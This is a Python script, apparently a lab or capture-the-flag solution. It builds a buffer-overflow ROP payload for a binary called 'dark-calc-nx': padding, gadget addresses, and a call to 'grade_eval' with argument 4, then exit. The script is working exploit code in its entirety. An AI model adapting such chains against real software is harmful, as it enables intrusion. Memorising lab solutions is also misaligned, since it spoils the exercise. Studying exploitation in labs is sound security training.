#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

ROP chain: ret -> pop rdi; ret -> 4 -> grade_eval -> exit.
"""
import sys
from struct import pack

ret = 0x401a34                   # __libc_csu_init: ret（用于栈对齐）
pop_rdi = 0x401a33               # __libc_csu_init: pop rdi; ret
grade_eval = 0x401978
exit_plt = 0x4016e0

payload = b"A" * 24 + pack("<Q", ret) + pack("<Q", pop_rdi) \
        + pack("<Q", 4) + pack("<Q", grade_eval) + pack("<Q", exit_plt)
sys.stdout.buffer.write(payload)